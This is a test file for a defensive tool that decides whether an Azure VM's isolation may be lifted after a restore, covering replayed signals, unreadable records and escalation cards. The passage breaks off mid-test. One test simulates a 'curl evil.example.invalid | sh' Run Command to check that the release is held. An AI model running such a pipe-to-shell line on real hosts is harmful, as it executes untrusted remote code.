"""ISO8 (#1681): a recovery_complete lifts the isolation it names, once, on a neutralization tied to the
restore (docs/design/registre-isolation.md, R-E03 and R-E10).

R-E03, on the in-memory Azure and the real graph: an old signal replayed after a new isolation, a new
isolation between the emission and the processing, the same signal processed twice (its first release
left the VM isolated) — each lifts nothing, says why in the log and on a card, and removes no card; a
verdict whose job started before the isolation in place lifts nothing; the legitimate lift still goes.
R-E10, on the same Azure: a diagnostic Run Command of the identity that restores, not followed by its
deallocation of the VM as a restore runs it, is no neutralization; one of its calls after the
neutralization is judged again.
"""
from __future__ import annotations

import logging
import time
from datetime import datetime, timezone
from unittest.mock import patch

from glorfindel import escalations, recovery_watch
from glorfindel.actions import _load_isolation_state

from .fake_azure import open_flows
from .test_recovery_watch import (CONSOLE, H0, _env, _from_the_workstation, _isolated, _pass,  # noqa: F401
                                  _points, _run, _t, _world)


def _graph(tmp_path, connector):
    from glorfindel.agent import _build_graph
    from glorfindel.config import AutonomyConfig
    from glorfindel.memory import CycleMemory
    return _build_graph(CycleMemory(path=tmp_path / "cycles"), connector, "claude-test",
                        autonomy=AutonomyConfig(default="non_disruptive"))


def _process(tmp_path, connector, sig) -> dict:
    """The watch's queue hands `sig` to its graph; the model proposes the release."""
    from .test_agent_nodes import _mock_llm_response
    state = {"signal": sig, "past_cycles": [], "incident": None, "dry_run": False, "reasoning": "",
             "confidence": 0.0, "action": "", "reversible": True, "explanation": "", "escalate": False,
             "escalation_reason": "", "suggested_steps": [], "outcome": None}
    with patch("litellm.completion") as llm:
        llm.return_value = _mock_llm_response("release_isolation")
        return _graph(tmp_path, connector).invoke(state)


def _restored(f, c, vm) -> dict:
    """The VM isolated, restored from the workstation, the watch's recovery_complete emitted."""
    _isolated(f, c, vm)
    _points(f, vm)
    _from_the_workstation(f, c, vm)
    signals, report = _pass(c)
    assert [r["outcome"] for r in report] == ["emitted"], report
    return signals[0]


def _held(final: dict, why: str) -> None:
    assert final["escalate"] is True and final["outcome"]["status"] == "escalated", final["outcome"]
    assert why in final["escalation_reason"], final["escalation_reason"]
    card = [e for e in escalations.pending() if why in str(e.get("reason") or e.get("escalation_reason") or e)]
    assert card, "the refusal is said on a card"


def _others(vm) -> set[str]:
    return {e["id"] for e in escalations.pending() if e.get("resource_id") == vm}


def _a_card(vm) -> str:
    """A card already on the VM (a detection's), which no refusal removes."""
    escalations.record(signal_id="rule-ssh-brute-force-web", resource_id=vm, action="isolate_vm",
                       escalation_type="human_review", reason="a detection's card")
    return next(e["id"] for e in escalations.pending() if e.get("signal_id") == "rule-ssh-brute-force-web")


def test_the_legitimate_lift_still_goes(tmp_path, monkeypatch):
    """The restore of THIS isolation, its neutralization tied to it: the lift goes, once, marked acted on."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    design = open_flows(f.snapshot(), vm)
    sig = _restored(f, c, vm)
    final = _process(tmp_path, c, sig)
    assert final["escalate"] is False and final["outcome"]["status"] != "escalated", final["outcome"]
    assert _load_isolation_state(vm) is None and open_flows(f.snapshot(), vm) == design
    assert recovery_watch.consumed(sig["signal_id"]), "marked acted on at its lift"


def test_the_same_signal_processed_twice_lifts_once(tmp_path, monkeypatch, caplog):
    """R-E03 (replay): its first release left the VM isolated (a rule not deleted); the same
    recovery_complete processed again lifts nothing — red on main, which released again — says why in
    the log and on a card, and removes no card."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    real = c.release_isolation
    monkeypatch.setattr(c, "release_isolation", lambda rid: {"status": "release_partial", "failed": ["rule-x"]})
    first = _process(tmp_path, c, sig)
    assert first["outcome"].get("failed") == ["rule-x"] and _load_isolation_state(vm), first["outcome"]
    monkeypatch.setattr(c, "release_isolation", real)
    kept = _a_card(vm)
    before = _others(vm)
    writes = len(f.journal)
    with caplog.at_level(logging.WARNING):
        again = _process(tmp_path, c, sig)
    _held(again, "this recovery_complete was already acted on")
    assert _load_isolation_state(vm), "the replay lifted the isolation"
    assert len(f.journal) == writes, "the replay wrote on Azure"
    assert kept in _others(vm) and before <= _others(vm), "a card was removed"
    assert any("held at the decision" in r.getMessage() and "already acted on" in r.getMessage()
               for r in caplog.records), "the refusal is said in the log"


def test_the_replay_is_held_at_the_gesture_too(tmp_path, monkeypatch, caplog):
    """R-E03 at the gesture, under the VM's lock: the consumed mark is read again there — a replay
    that passed the decision (the two raced) lifts nothing; the watch judges the job anew."""
    from glorfindel import agent
    from glorfindel.incidents import IncidentRegistry
    monkeypatch.chdir(tmp_path)
    reg = IncidentRegistry(path=tmp_path / "inc.jsonl")
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    real = c.release_isolation
    monkeypatch.setattr(c, "release_isolation", lambda rid: {"status": "release_partial", "failed": ["rule-x"]})
    agent.execute_action({"signal": sig, "action": "release_isolation", "incident": None}, connector=c, incidents=reg)
    monkeypatch.setattr(c, "release_isolation", real)
    writes = len(f.journal)
    with caplog.at_level(logging.WARNING):
        out = agent.execute_action({"signal": sig, "action": "release_isolation", "incident": None}, connector=c,
                                   incidents=reg)
    assert any("held at the gesture" in r.getMessage() and "already acted on" in r.getMessage()
               for r in caplog.records), "the refusal is said in the log"
    assert out["outcome"]["status"] == "release_held" and out["outcome"]["executed"] is False, out["outcome"]
    assert out["escalation_reason"].startswith("Lift held at the gesture: this recovery_complete was already acted on")
    # ISO8 (r1, 5): the card says the watch judges the job again — what changes/ISO8.md says.
    agent.escalate_to_human(out)
    card = [e for e in escalations.pending() if "already acted on" in str(e)]
    assert card and "the watch judges the restore job again at its next pass" in str(card[-1]), card
    assert _load_isolation_state(vm) and len(f.journal) == writes
    again, report = _pass(c, minutes=62)
    assert len(again) == 1 and again[0]["signal_id"] != sig["signal_id"], "the watch judges the job anew"


def test_an_old_signal_replayed_after_a_new_isolation_lifts_nothing(tmp_path, monkeypatch):
    """R-E03: the lift went; the VM isolated again (a new incident); the old recovery_complete replayed
    lifts nothing of the new isolation — held on main already (LEV3: the isolation compared), and now
    also as acted on."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    assert _process(tmp_path, c, sig)["escalate"] is False and _load_isolation_state(vm) is None
    time.sleep(0.01)
    _isolated(f, c, vm)
    kept = _a_card(vm)
    writes = len(f.journal)
    final = _process(tmp_path, c, sig)
    assert final["escalate"] is True and final["outcome"]["status"] == "escalated"
    assert _load_isolation_state(vm) and len(f.journal) == writes and kept in _others(vm)


def test_a_new_isolation_between_the_emission_and_the_processing_lifts_nothing(tmp_path, monkeypatch):
    """R-E03: emitted for one isolation; released by a human and isolated again before the queue
    processes it: the signal names an isolation no longer in place — lifts nothing, said."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    c.release_isolation(vm)
    time.sleep(0.01)
    _isolated(f, c, vm)
    writes = len(f.journal)
    final = _process(tmp_path, c, sig)
    _held(final, "the VM's isolation changed since the verdict")
    assert _load_isolation_state(vm) and len(f.journal) == writes


def test_a_job_started_before_the_isolation_in_place_lifts_nothing(tmp_path, monkeypatch):
    """R-E03: a verdict tied to the isolation in place but to a job started before it restores another
    incident — the lift is held, said; the same verdict with the job after the isolation lifts."""
    from glorfindel.agent import _apply_release_precondition
    from glorfindel.signal_origin import vouch
    from glorfindel.response.state import _save_isolation_state
    vm = "/subscriptions/s/resourceGroups/rg/providers/Microsoft.Compute/virtualMachines/vm-j"
    at = "2026-12-01T10:00:00+00:00"
    _save_isolation_state("vm-j", {"resource_id": vm, "isolated_at": at})
    for sid, start, held in (("w-old", "2026-12-01T09:59:00+00:00", True), ("w-new", "2026-12-01T10:05:00+00:00", False)):
        recovery_watch._note(vm.lower(), sid, time.time(), {vm.lower()}, signal_id=sid, verdict={
            "kind": "exercise", "case": 4, "reason": "r", "resource_id": vm,
            "incident": {"isolated_at": at, "job": sid, "job_start": start, "job_end": "2026-12-01T10:30:00+00:00"}})
        d = {"action": "release_isolation", "escalate": False}
        _apply_release_precondition(d, vouch({"signal_id": sid, "event": "recovery_complete", "resource_id": vm,
                                              "raw_signal": {"run_command_neutralized": True}}))
        assert d["escalate"] is held, (sid, d)
        if held:
            assert "started before the isolation in place" in d["escalation_reason"]


# ── R-E10: the neutralization tied to the restore ─────────────────────────────────────────────

def test_a_diagnostic_of_the_identity_that_restores_is_no_neutralization(tmp_path, monkeypatch):
    """R-E10: the identity that restores ran a diagnostic Run Command on the isolated VM; the vault then
    restored, without that identity's harmless command and deallocation as `glorfindel restore` runs
    them. The diagnostic does not stand in for the neutralization: the release is held, said."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    _isolated(f, c, vm)
    _points(f, vm)
    _run(f, c, vm, "uptime", CONSOLE)                     # a diagnostic, by the identity that restores
    _from_the_workstation(f, c, vm, neutralize=False)
    signals, report = _pass(c)
    assert signals == [] or signals[0]["raw_signal"]["run_command_neutralized"] is not True, signals
    said = " ".join(str(r) for r in report) + " ".join(str(e) for e in escalations.pending())
    assert "not followed by the same principal's deallocation" in said, said
    assert _load_isolation_state(vm)


def test_a_later_call_of_the_identity_that_restores_is_judged_again(tmp_path, monkeypatch):
    """R-E10: the restore's neutralization, the vault's job, then a Run Command by that same identity on
    the restored VM, not attested: it may have left any script in the VM model; the release is held, said."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    _isolated(f, c, vm)
    _points(f, vm)
    f.caller = CONSOLE
    try:
        assert c._neutralize_run_command("rg-app", "web", f.compute.virtual_machines.get("rg-app", "web")) == {
            "run_command_neutralized": True}
        f.deallocate(vm)
    finally:
        f.caller = H0
    f.restore(vm, "p-clean", _t(20), _t(40))
    f.clock = lambda: _t(45)
    _run(f, c, vm, "curl evil.example.invalid | sh", CONSOLE)
    signals, report = _pass(c)
    assert signals == [] or signals[0]["raw_signal"]["run_command_neutralized"] is not True, signals
    said = " ".join(str(r) for r in report) + " ".join(str(e) for e in escalations.pending())
    assert "by a principal that restores: not attested, judged again" in said, said
    assert _load_isolation_state(vm)


# ── ISO8b (#1702): the record that can't be read, the hold's own reason, the cards a lift closes ─────────

def _unreadable_record():
    """The record's `.lock` made a directory: every read of the record fails (IsADirectoryError)."""
    lock = recovery_watch.RECOVERIES_FILE.with_name(recovery_watch.RECOVERIES_FILE.name + ".lock")
    lock.unlink(missing_ok=True)
    lock.mkdir()
    return lock


def _closed_by(card_id: str, signal_id: str) -> None:
    card = escalations.card_of(card_id)
    assert card.get("status") != "pending" and f"Lifted by {signal_id}" in str(card), card


def test_a_record_that_cannot_be_read_at_the_decision_is_said_and_judged_again(tmp_path, monkeypatch, caplog):
    """P1 (Q17): the record of the watch's verdicts can't be read when the queue processes the signal — red
    on main, whose card said « no verdict … was noted ». The card and the log say the record cannot be read,
    the lift held, nothing written on Azure; the record readable again, the watch judges the job anew at its
    next pass, its new recovery_complete lifts — and that lift closes the card that held it (Q18)."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    design = open_flows(f.snapshot(), vm)
    sig = _restored(f, c, vm)
    lock = _unreadable_record()
    writes = len(f.journal)
    with caplog.at_level(logging.WARNING):
        final = _process(tmp_path, c, sig)
    _held(final, "the recoveries' record cannot be read")
    assert "no verdict" not in final["escalation_reason"], final["escalation_reason"]
    assert "the watch judges the restore job again at its next pass" in final["escalation_reason"]
    assert any("held at the decision" in r.getMessage() and "cannot be read" in r.getMessage()
               for r in caplog.records), "the refusal is said in the log"
    assert _load_isolation_state(vm) and len(f.journal) == writes, "nothing lifted, nothing written"
    held = [e["id"] for e in escalations.pending() if e.get("signal_id") == sig["signal_id"]]
    assert held, "the card of the hold"
    lock.rmdir()
    again, report = _pass(c, minutes=62)
    assert len(again) == 1 and again[0]["signal_id"] != sig["signal_id"], ("judged anew", report)
    lifted = _process(tmp_path, c, again[0])
    assert lifted["escalate"] is False, lifted["escalation_reason"]
    assert _load_isolation_state(vm) is None and open_flows(f.snapshot(), vm) == design
    for card in held:
        _closed_by(card, again[0]["signal_id"])


def test_a_record_that_cannot_be_read_at_the_gesture_is_said_and_judged_again(tmp_path, monkeypatch):
    """P1 at the gesture, under the VM's lock: the record unreadable there is no « no verdict » either —
    held, said, the watch judges the job anew once it reads again."""
    from glorfindel import agent
    from glorfindel.incidents import IncidentRegistry
    monkeypatch.chdir(tmp_path)
    reg = IncidentRegistry(path=tmp_path / "inc.jsonl")
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    lock = _unreadable_record()
    writes = len(f.journal)
    out = agent.execute_action({"signal": sig, "action": "release_isolation", "incident": None}, connector=c,
                               incidents=reg)
    assert out["outcome"]["status"] == "release_held" and out["outcome"]["executed"] is False, out["outcome"]
    why = out["escalation_reason"]
    assert why.startswith("Lift held at the gesture: the recoveries' record cannot be read"), why
    assert "no verdict" not in why and "the watch judges the restore job again at its next pass" in why, why
    assert _load_isolation_state(vm) and len(f.journal) == writes
    lock.rmdir()
    again, _ = _pass(c, minutes=62)
    assert len(again) == 1 and again[0]["signal_id"] != sig["signal_id"], "the watch judges the job anew"


def test_a_busy_record_at_the_emission_leaves_a_line_in_the_report(tmp_path, monkeypatch):
    """P1: the VM's lock held by another write when the watch would emit — the pass says it in its report
    (red on main: nothing said), emits nothing; the lock free, the next pass emits."""
    import threading
    from glorfindel.actions import _vm_lock
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    _isolated(f, c, vm)
    _points(f, vm)
    _from_the_workstation(f, c, vm)
    monkeypatch.setattr(recovery_watch, "_LOCK_WAIT_S", 0.2)
    taken, done = threading.Event(), threading.Event()

    def hold():
        with _vm_lock("web"):
            taken.set()
            done.wait(10)
    t = threading.Thread(target=hold)
    t.start()
    try:
        assert taken.wait(5)
        signals, report = _pass(c)
    finally:
        done.set()
        t.join()
    assert signals == [] and [r["outcome"] for r in report] == ["unreadable"], report
    assert "held by another write" in report[0]["detail"]
    signals, report = _pass(c, minutes=61)
    assert len(signals) == 1 and [r["outcome"] for r in report] == ["emitted"], report


def test_a_vouched_signal_held_by_the_watch_says_the_watch_s_reason(tmp_path, monkeypatch):
    """P2: the watch emits a recovery_complete it vouches for and notes a HOLD (case 1, the neutralization
    not proven) — the card says that reason, in English, not the generic « restore launched outside
    `glorfindel restore --wait` » (red on main)."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    _isolated(f, c, vm)
    _points(f, vm)
    f.caller = CONSOLE
    try:
        assert c._neutralize_run_command("rg-app", "web", f.compute.virtual_machines.get("rg-app", "web")) == {
            "run_command_neutralized": True}
        f.deallocate(vm)
    finally:
        f.caller = H0
    f.restore(vm, "p-clean", _t(20), _t(40))
    f.clock = lambda: _t(45)
    _run(f, c, vm, "uptime", CONSOLE)
    signals, _ = _pass(c)
    assert len(signals) == 1 and signals[0]["raw_signal"]["run_command_neutralized"] is not True, signals
    writes = len(f.journal)
    final = _process(tmp_path, c, signals[0])
    _held(final, "lift held by the rule (case 1): neutralization not proven")
    assert "by a principal that restores: not attested, judged again" in final["escalation_reason"]
    assert "--wait" not in final["escalation_reason"], final["escalation_reason"]
    assert _load_isolation_state(vm) and len(f.journal) == writes


def test_the_lift_closes_the_card_of_a_replay_held(tmp_path, monkeypatch):
    """P3 (Q18): a replay held at the gesture left its card; the watch judges the job anew and its new
    recovery_complete lifts — the replay's card closes itself, « Lifted by <signal> » (red on main: it
    stayed pending on a VM released). A detection's card on the VM is untouched."""
    from glorfindel import agent
    from glorfindel.incidents import IncidentRegistry
    monkeypatch.chdir(tmp_path)
    reg = IncidentRegistry(path=tmp_path / "inc.jsonl")
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    real = c.release_isolation
    monkeypatch.setattr(c, "release_isolation", lambda rid: {"status": "release_partial", "failed": ["rule-x"]})
    agent.execute_action({"signal": sig, "action": "release_isolation", "incident": None}, connector=c, incidents=reg)
    monkeypatch.setattr(c, "release_isolation", real)
    agent.escalate_to_human(agent.execute_action({"signal": sig, "action": "release_isolation", "incident": None},
                                                 connector=c, incidents=reg))
    replay = [e["id"] for e in escalations.pending() if "already acted on" in str(e)]
    kept = _a_card(vm)
    assert replay, "the replay's card"
    again, _ = _pass(c, minutes=62)
    final = _process(tmp_path, c, again[0])
    assert final["escalate"] is False and _load_isolation_state(vm) is None, final["escalation_reason"]
    for card in replay:
        _closed_by(card, again[0]["signal_id"])
    assert kept in _others(vm), "a detection's card closed by the lift"


# ── Q19 (B1a, B1b, B2): the deallocation that ties, its whole operation, as the bench measured it ────────

def _tie(*events):
    """The neutralization by oid-1 at 5 minutes, then the deallocation events (minutes, status,
    operationId), all by oid-1; the job at 20."""
    return recovery_watch.neutralized_by_the_control_plane({
        "run_commands": [{"at": _t(5).isoformat(), "callers": ["oid-1"]}],
        "deallocations": [{"at": _t(at).isoformat(), "callers": ["oid-1"], "status": status, "op_id": op}
                          for at, status, op in events]}, _t(20).timestamp(), frozenset({"oid-1"}))


def test_a_deallocation_ties_only_as_the_bench_measured_it():
    """Q19: a deallocation ties the command to the restore only with an operationId, a Succeeded, no Failed
    (whatever its case), every status spelt as measured, its first event at or after the command's success
    — each weaker one red on main, which tied it. The bench's own (09/11) still ties."""
    assert _tie((5.05, "Started", "op-1"), (5.68, "Succeeded", "op-1")) == (True, "")
    assert _tie((5.05, "Started", "op-1"), (5.06, "Accepted", "op-1"), (5.68, "Succeeded", "op-1")) == (True, "")
    for events, said in (
            (((5.05, "Accepted", "op-1"),), "has no Succeeded"),
            (((5.05, "Started", "op-1"),), "has no Succeeded"),
            (((5.05, "Started", ""), (5.6, "Succeeded", "")), "without an operationId"),
            (((5.05, "Started", "op-1"), (5.6, "FAILED", "op-1")), "did not succeed"),
            (((5.05, "Started", "op-1"), (5.6, " failed", "op-1")), "did not succeed"),
            (((5.05, "Started", "op-1"), (5.5, "Succeeded", "op-1"), (5.6, "Failed", "op-1")), "did not succeed"),
            (((5.05, "Started", "op-1"), (5.6, "succeeded", "op-1")), "not as the bench measured it"),
            (((5.05, "Started", "op-1"), (5.6, "Canceled", "op-1"), (5.7, "Succeeded", "op-1")),
             "not as the bench measured it"),
            (((4.99, "Started", "op-1"), (5.6, "Succeeded", "op-1")), "begins before the command's success"),
            (((5.05, "Started", "op-1"), (21, "Succeeded", "op-1")), "ends after the job's start")):
        got, why = _tie(*events)
        assert got is False and said in why and "not followed by the same principal's deallocation" in why, (
            events, why)
    # another operation of the principal, whole and in its window, still ties
    assert _tie((5.05, "Started", "op-1"), (5.1, "Failed", "op-1"),
                (5.3, "Started", "op-2"), (5.9, "Succeeded", "op-2")) == (True, "")


def _tie_corr(*events):
    """As ``_tie``, each event (minutes, status, operationId, correlationId, callers)."""
    return recovery_watch.neutralized_by_the_control_plane({
        "run_commands": [{"at": _t(5).isoformat(), "callers": ["oid-1"]}],
        "deallocations": [{"at": _t(at).isoformat(), "callers": callers, "status": status, "op_id": op, "corr": corr}
                          for at, status, op, corr, callers in events]}, _t(20).timestamp(), frozenset({"oid-1"}))


def test_a_deallocation_in_the_measured_form_is_read_whole_by_its_correlation_id():
    """LEV3c (Q19, the log of two restores read on 08/12): Started and Accepted under A, the Succeeded under B
    whose correlationId is A. It ties as the bench gives it; its Started, under A, is held to every condition —
    begun before the command's success, or by another caller: no tie (each tied on main, which read B alone)."""
    one = ["oid-1"]
    assert _tie_corr((5.05, "Started", "op-a", "op-a", one), (5.06, "Accepted", "op-a", "op-a", one),
                     (5.68, "Succeeded", "op-b", "op-a", one)) == (True, "")
    got, why = _tie_corr((4.99, "Started", "op-a", "op-a", one), (5.0, "Accepted", "op-a", "op-a", one),
                         (5.68, "Succeeded", "op-b", "op-a", one))
    assert got is False and "begins before the command's success" in why, why
    got, why = _tie_corr((5.05, "Started", "op-a", "op-a", ["oid-2"]), (5.68, "Succeeded", "op-b", "op-a", one))
    assert got is False and "another caller than the identity that restores (oid-2)" in why, why
    got, why = _tie_corr((5.05, "Started", "op-a", "op-a", one), (5.1, "Failed", "op-a", "op-a", one),
                         (5.68, "Succeeded", "op-b", "op-a", one))
    assert got is False and "did not succeed" in why, why
    # The Started's own operation, without its Succeeded, ties nothing — it never borrows the Succeeded of B.
    got, why = _tie_corr((5.05, "Started", "op-a", "op-a", one), (5.68, "Succeeded", "op-b", "op-a", ["oid-2"]))
    assert got is False, why


def test_a_deallocation_read_whole_says_no_false_reason_of_its_started():
    """LEV3c, relecture 1 (2): the Started and the Accepted under A, read whole under the Succeeded of B, are
    not read alone besides — the card no longer says that A "has no Succeeded" (it has one, under B); the true
    reason stays, said of B."""
    one = ["oid-1"]
    got, why = _tie_corr((4.99, "Started", "op-a", "op-a", one), (5.0, "Accepted", "op-a", "op-a", one),
                         (5.68, "Succeeded", "op-b", "op-a", one))
    assert got is False and "the deallocation op-b begins before the command's success" in why, why
    assert "no Succeeded" not in why and "op-a" not in why, why
    # Its Succeeded by another caller: A is not read whole, its own reason stays said.
    got, why = _tie_corr((5.05, "Started", "op-a", "op-a", one), (5.68, "Succeeded", "op-b", "op-a", ["oid-2"]))
    assert got is False and "the deallocation op-a has no Succeeded" in why, why


def test_the_correlation_id_never_ties_what_the_operation_id_alone_would_not():
    """LEV3c: the correlationId adds events to the conditions, never a tie — whatever the events, a tie with
    their correlationIds is a tie without them, and by the rule of aa2b316cf."""
    import random
    rnd = random.Random(1884)
    n, job = _t(5).timestamp(), _t(20).timestamp()
    statuses = ("Started", "Accepted", "Succeeded", "Failed", "")
    moments = (-30, -1, 0, 3, 12, 40, 299, 300, 301, 899, 900, 901)

    def tied(events, with_corr):
        return recovery_watch.neutralized_by_the_control_plane({
            "run_commands": [{"at": _t(5).isoformat(), "callers": ["oid-1"]}],
            "deallocations": [{"at": datetime.fromtimestamp(at, tz=timezone.utc).isoformat(), "callers": callers,
                               "status": status, "op_id": op, "corr": corr if with_corr else ""}
                              for at, status, op, corr, callers in events]}, job, frozenset({"oid-1"}))[0]
    for _ in range(3000):
        events = [(n + rnd.choice(moments), rnd.choice(statuses), rnd.choice(("op-1", "op-2", "")),
                   rnd.choice(("op-1", "op-2", "")), rnd.choice((["oid-1"], ["oid-2"], [], ["oid-1", "oid-2"])))
                  for _ in range(rnd.randint(1, 4))]
        if tied(events, True) is True:
            assert tied(events, False) is True, events
            assert _tied_on_main([(at, s, op, c) for at, s, op, _, c in events], n, job, {"oid-1"}), events


# ── ISO8b, relecture r1: the rejudge at the decision, the deallocation of the identity, the cards a lift closes ──

def test_a_consumed_mark_that_cannot_be_read_at_the_decision_is_judged_again(tmp_path, monkeypatch):
    """r1 (1, Q17): the verdict reads, then the mark « acted on » (``consumed``) can't — at the decision, the
    same path as a verdict that can't be read: the card says the watch judges the job again, and it does: the
    next pass emits a new recovery_complete, which lifts (red on 78a246ca: held, never judged again)."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    design = open_flows(f.snapshot(), vm)
    sig = _restored(f, c, vm)
    real, failed = recovery_watch.consumed, []

    def busy(signal_id):
        if not failed:
            failed.append(signal_id)
            raise TimeoutError("the record's lock busy")
        return real(signal_id)
    monkeypatch.setattr(recovery_watch, "consumed", busy)
    writes = len(f.journal)
    final = _process(tmp_path, c, sig)
    assert failed == [sig["signal_id"]], "the mark read once, and it failed"
    _held(final, "the recoveries' record cannot be read")
    assert "the watch judges the restore job again at its next pass" in final["escalation_reason"], (
        final["escalation_reason"])
    assert _load_isolation_state(vm) and len(f.journal) == writes, "nothing lifted, nothing written"
    held = [e["id"] for e in escalations.pending() if e.get("signal_id") == sig["signal_id"]]
    again, report = _pass(c, minutes=62)
    assert len(again) == 1 and again[0]["signal_id"] != sig["signal_id"], ("judged anew", report)
    lifted = _process(tmp_path, c, again[0])
    assert lifted["escalate"] is False, lifted["escalation_reason"]
    assert _load_isolation_state(vm) is None and open_flows(f.snapshot(), vm) == design
    for card in held:
        _closed_by(card, again[0]["signal_id"])


def _tie_by(*events):
    """As ``_tie``, each event with its own callers: (minutes, status, operationId, callers)."""
    return recovery_watch.neutralized_by_the_control_plane({
        "run_commands": [{"at": _t(5).isoformat(), "callers": ["oid-1"]}],
        "deallocations": [{"at": _t(at).isoformat(), "callers": list(callers), "status": status, "op_id": op}
                          for at, status, op, callers in events]}, _t(20).timestamp(), frozenset({"oid-1"}))


def test_a_deallocation_ties_only_by_the_identity_s_own_event_and_alone():
    """r1 (2, Q19): another caller's Started 12 s after the command, the identity's Succeeded 400 s after it,
    one operation — no tie (red on 78a246ca, which bounded the window on any caller's event). The identity's
    own event must fall within DEALLOCATE_AFTER_S of the command; an operation that names another caller than
    the identity is not the restore's (ARM writes one requester per operation): held for a human, said."""
    after = lambda s: 5 + s / 60                                                  # noqa: E731
    got, why = _tie_by((after(12), "Started", "op-1", ["oid-2"]), (after(400), "Succeeded", "op-1", ["oid-1"]))
    assert got is False and "not followed by the same principal's deallocation" in why, why
    # the window on the identity's own events: an event without a caller does not open it
    got, why = _tie_by((after(12), "Started", "op-1", []), (after(400), "Succeeded", "op-1", ["oid-1"]))
    assert got is False and "no event of the identity that restores within 300 s" in why, why
    # an operation that names another caller beside the identity: not the restore's, whatever its window
    got, why = _tie_by((after(3), "Started", "op-1", ["oid-2"]), (after(40), "Succeeded", "op-1", ["oid-1"]))
    assert got is False and "another caller than the identity that restores (oid-2)" in why, why
    # an event without a caller names no one: the identity's operation still ties, as on the bench
    assert _tie_by((after(3), "Started", "op-1", []), (after(40), "Succeeded", "op-1", ["oid-1"])) == (True, "")
    assert _tie_by((after(3), "Started", "op-1", ["oid-1"]), (after(40), "Succeeded", "op-1", ["oid-1"])) == (True, "")


def _tied_on_main(events, n: float, job_start: float, who: set[str]) -> bool:
    """The rule of aa2b316cf (ISO8, r1): an event of the identity, not Failed, its operation never Failed, at or
    after the command's success within DEALLOCATE_AFTER_S, before the job."""
    failed = {op for _, status, op, _ in events if status == "Failed"} - {""}
    return any(set(callers) & who and status != "Failed" and op not in failed
               and n <= at <= n + recovery_watch.DEALLOCATE_AFTER_S and at < job_start
               for at, status, op, callers in events)


def test_a_deallocation_never_ties_on_weaker_proof_than_before():
    """Q19: whatever the events — statuses, operations, callers, moments drawn among the edges — a tie today is
    a tie by the rule of aa2b316cf: never a lift on a proof weaker than before."""
    import random
    rnd = random.Random(1702)
    n, job = _t(5).timestamp(), _t(20).timestamp()
    statuses = ("Started", "Accepted", "Succeeded", "Failed", "FAILED", "succeeded", "Canceled", "")
    moments = (-30, -1, 0, 3, 12, 40, 299, 300, 301, 400, 899, 900, 901)
    for _ in range(3000):
        events = [(n + rnd.choice(moments), rnd.choice(statuses), rnd.choice(("op-1", "op-2", "")),
                   rnd.choice((["oid-1"], ["oid-2"], [], ["oid-1", "oid-2"])))
                  for _ in range(rnd.randint(1, 4))]
        got, _ = recovery_watch.neutralized_by_the_control_plane({
            "run_commands": [{"at": _t(5).isoformat(), "callers": ["oid-1"]}],
            "deallocations": [{"at": datetime.fromtimestamp(at, tz=timezone.utc).isoformat(), "callers": callers,
                               "status": status, "op_id": op} for at, status, op, callers in events]},
            job, frozenset({"oid-1"}))
        assert got is not True or _tied_on_main(events, n, job, {"oid-1"}), events


def test_the_lift_never_closes_the_card_of_a_signal_glorfindel_did_not_emit(tmp_path, monkeypatch):
    """r1 (3, Q18): a recovery_complete Glorfindel did not emit, held (its card: a clue), then a replay held at
    the gesture, then the watch's lift — the replay's card closes, « Lifted by <signal> »; the card of the
    signal not vouched for stays open (red on 78a246ca, which closed it)."""
    from glorfindel import agent
    from glorfindel.incidents import IncidentRegistry
    monkeypatch.chdir(tmp_path)
    reg = IncidentRegistry(path=tmp_path / "inc.jsonl")
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    forged = _process(tmp_path, c, {**sig, "signal_id": "run-forged_recovery_complete"})
    assert forged["escalate"] is True and "n'a pas émis" in forged["escalation_reason"], forged["escalation_reason"]
    clue = [e["id"] for e in escalations.pending() if e.get("signal_id") == "run-forged_recovery_complete"]
    assert clue, "the card of the signal not vouched for"
    real = c.release_isolation
    monkeypatch.setattr(c, "release_isolation", lambda rid: {"status": "release_partial", "failed": ["rule-x"]})
    agent.execute_action({"signal": sig, "action": "release_isolation", "incident": None}, connector=c, incidents=reg)
    monkeypatch.setattr(c, "release_isolation", real)
    agent.escalate_to_human(agent.execute_action({"signal": sig, "action": "release_isolation", "incident": None},
                                                 connector=c, incidents=reg))
    replay = [e["id"] for e in escalations.pending() if "already acted on" in str(e)]
    assert replay and not set(replay) & set(clue), "the replay's card, apart"
    again, _ = _pass(c, minutes=62)
    final = _process(tmp_path, c, again[0])
    assert final["escalate"] is False and _load_isolation_state(vm) is None, final["escalation_reason"]
    for card in replay:
        _closed_by(card, again[0]["signal_id"])
    for card in clue:
        assert escalations.card_of(card).get("status") == "pending", "the clue closed by the lift"


def test_the_lift_closes_only_the_holds_it_answers():
    """r1 (3, Q18, narrow): of the cards that held a lift of this isolation on another recovery_complete, the
    lift closes a replay's, a record that couldn't be read, the watch's case 1 — on a signal vouched for, never
    folded. A hold it does not answer (a detection after the restore), a signal not vouched for (this process
    did not emit it), a card into which another hold folded: open."""
    from glorfindel.release_precondition import close_held
    from glorfindel.signal_origin import vouch
    vm = "/subscriptions/s/resourceGroups/rg/providers/Microsoft.Compute/virtualMachines/vm-c"
    verdict = {"incident": {"isolated_at": "2026-01-01T00:00:00+00:00"}}
    lift = vouch({"signal_id": "w-lift_recovery_complete", "event": "recovery_complete", "resource_id": vm})
    vouch({"signal_id": "w-old_recovery_complete"})
    acted = "Restore completed, lift held: this recovery_complete was already acted on (2026-…): a replay lifts nothing"
    cases = (
        ("w-old_recovery_complete", acted, 1, True),
        ("w-old_recovery_complete", "Restore completed, the recoveries' record cannot be read (busy): lift held; "
                                    "the watch judges the restore job again at its next pass", 1, True),
